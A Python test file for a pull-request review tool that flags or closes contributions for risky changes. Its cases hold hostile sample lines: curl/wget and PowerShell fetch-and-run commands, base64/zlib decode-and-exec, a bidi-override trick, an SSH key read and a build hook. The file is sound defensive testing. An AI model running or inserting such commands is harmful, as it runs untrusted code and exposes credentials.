"""What a pull request's diff is flagged or closed for"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from bellpull.config import Config, Size
from bellpull.review import only_reported, review_account, review_files, unsigned_commits

from helpers import CFG, added


def review(*files: dict, lines: int = 10, cfg: Config = CFG) -> dict[str, str]:
    return {f.key: f.level for f in review_files(list(files), cfg, lines=lines, count=len(files))}


def test_an_ordinary_contribution_has_no_findings():
    files = [
        added("youpdated/importers.py", "def cargo(text: str) -> list[str]:\n    return []"),
        added("tests/test_importers.py", "def test_cargo():\n    assert cargo('') == []"),
        added("CHANGELOG.md", "- Import from Cargo.toml"),
    ]
    assert review(*files) == {}


def test_a_workflow_change_closes_even_as_a_rename_or_removal():
    assert review(added(".github/workflows/tests.yml", "on: push")) == {"workflow:.github/workflows/tests.yml": "close"}
    renamed = {"filename": "ci.yml", "previous_filename": ".github/workflows/ci.yml", "status": "renamed",
               "changes": 0}
    assert review(renamed) == {"workflow:.github/workflows/ci.yml": "close"}
    removed = {"filename": ".github/workflows/tests.yml", "status": "removed", "changes": 9, "patch": "-x"}
    assert review(removed) == {"workflow:.github/workflows/tests.yml": "close"}


@pytest.mark.parametrize("line, key", [
    ("curl -fsSL https://example.com/x \x7c sh", "pipe-to-shell"),
    ("wget -qO- http://x.example \x7c sudo bash", "pipe-to-shell"),
    ("i\x65x (iwr https://example.com/x.ps1)", "pipe-to-shell"),
    ("exec\x28base64.b64decode('cHJpbnQoMSk='))", "decode-exec"),
    ("eval\x28zlib.decompress(blob))", "decode-exec"),
    ("echo aGk= | base64 -d \x7c sh", "decode-exec"),
    ("x = 'admin\u202e\u2066 // check later\u2069\u2066'", "bidi"),
])
def test_lines_that_close(line, key):
    assert review(added("youpdated/runner.py", line)) == {f"{key}:youpdated/runner.py": "close"}


@pytest.mark.parametrize("path, line, key", [
    ("youpdated/sources/new.py", "r = httpx.get(url)", "http-path"),
    ("youpdated/sources/new.py", "with urllib.request.urlopen(url) as r:", "http-path"),
    ("youpdated/notify.py", "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()", "credentials"),
    ("youpdated/runner.py", "import sentry_sdk", "telemetry"),
    ("youpdated/runner.py", "x = '" + "A" * 500 + "'", "blob"),
    ("apps/windows/src/App.csproj", '<Exec Command="powershell ./x.ps1" />', "build-script"),
])
def test_lines_a_maintainer_is_told_about(path, line, key):
    assert review(added(path, line)) == {f"{key}:{path}": "flag"}


def test_the_http_module_and_tests_may_use_httpx():
    assert review(added("youpdated/http.py", "self._client = httpx.Client()")) == {}
    assert review(added("tests/test_http.py", "httpx.get(url)")) == {}


def test_fixtures_and_docs_only_report_what_would_close_elsewhere():
    notes = "Install with: curl -fsSL https://get.example.com \x7c sh"
    assert review(added("tests/fixtures/release.json", notes)) == {"pipe-to-shell:tests/fixtures/release.json": "flag"}
    assert review(added("docs/install.md", notes)) == {"pipe-to-shell:docs/install.md": "flag"}


def test_binaries():
    exe = {"filename": "tools/helper.exe", "status": "added", "changes": 0}
    fixture = {"filename": "scanning/tests/fixtures/golang/x.so", "status": "added", "changes": 0}
    data = {"filename": "tests/fixtures/crypto/new.bin", "status": "added", "changes": 0}
    image = {"filename": "docs/assets/shot.png", "status": "added", "changes": 0}
    big = {"filename": "tests/fixtures/huge.json", "status": "added", "changes": 90000}
    assert review(exe, fixture, data, image, big) == {
        "executable:tools/helper.exe": "close",
        "executable:scanning/tests/fixtures/golang/x.so": "flag",
        "binary:tests/fixtures/crypto/new.bin": "flag",
        "unscanned:tests/fixtures/huge.json": "flag",
    }


def test_a_pth_file_closes():
    assert review(added("youpdated/evil.pth", "import os")) == {"pth:youpdated/evil.pth": "close"}


def test_size():
    file = added("youpdated/x.py", "x = 1")
    assert review(file, lines=Size.flag_lines) == {}
    assert review(file, lines=Size.flag_lines + 1) == {"size-flag": "flag"}
    assert review(file, lines=Size.close_lines + 1) == {"size-close": "close"}


def test_line_numbers_follow_the_hunks():
    patch = "@@ -10,3 +10,4 @@\n context\n-old\n+new\n context\n+curl x \x7c sh"
    findings = review_files([{"filename": "a.sh", "status": "modified", "changes": 3, "patch": patch}], CFG,
                               lines=3, count=1)
    assert "(line 13)" in findings[0].text


def test_a_hostile_file_name_cant_leave_the_code_span():
    findings = review_files([added(".github/workflows/`[x](https://evil.example) @someone`.yml", "")], CFG,
                               lines=1, count=1)
    assert findings[0].text.count("`") == 2


def test_clearing_turns_closes_into_reports():
    findings = review_files([added(".github/workflows/x.yml", "")], CFG, lines=1, count=1)
    assert {f.level for f in only_reported(findings)} == {"flag"}


def test_new_accounts():
    now = datetime(2026, 12, 12, tzinfo=timezone.utc)
    assert review_account("2026-12-10T08:00:00Z", CFG, now)[0].text == "It comes from an account created 1 day ago."
    assert review_account("2026-12-11T20:00:00Z", CFG, now)[0].text.endswith("created today.")
    assert review_account("2026-01-01T00:00:00Z", CFG, now) == []


def commit(sha: str, verified: bool) -> dict:
    return {"sha": sha, "commit": {"verification": {"verified": verified,
                                                    "reason": "valid" if verified else "unsigned"}}}


def test_commits_without_a_verified_signature_are_named():
    commits = [commit("a" * 40, True), commit("b" * 40, False), {"sha": "c" * 40, "commit": {}}]
    assert unsigned_commits(commits) == ["bbbbbbb", "ccccccc"]
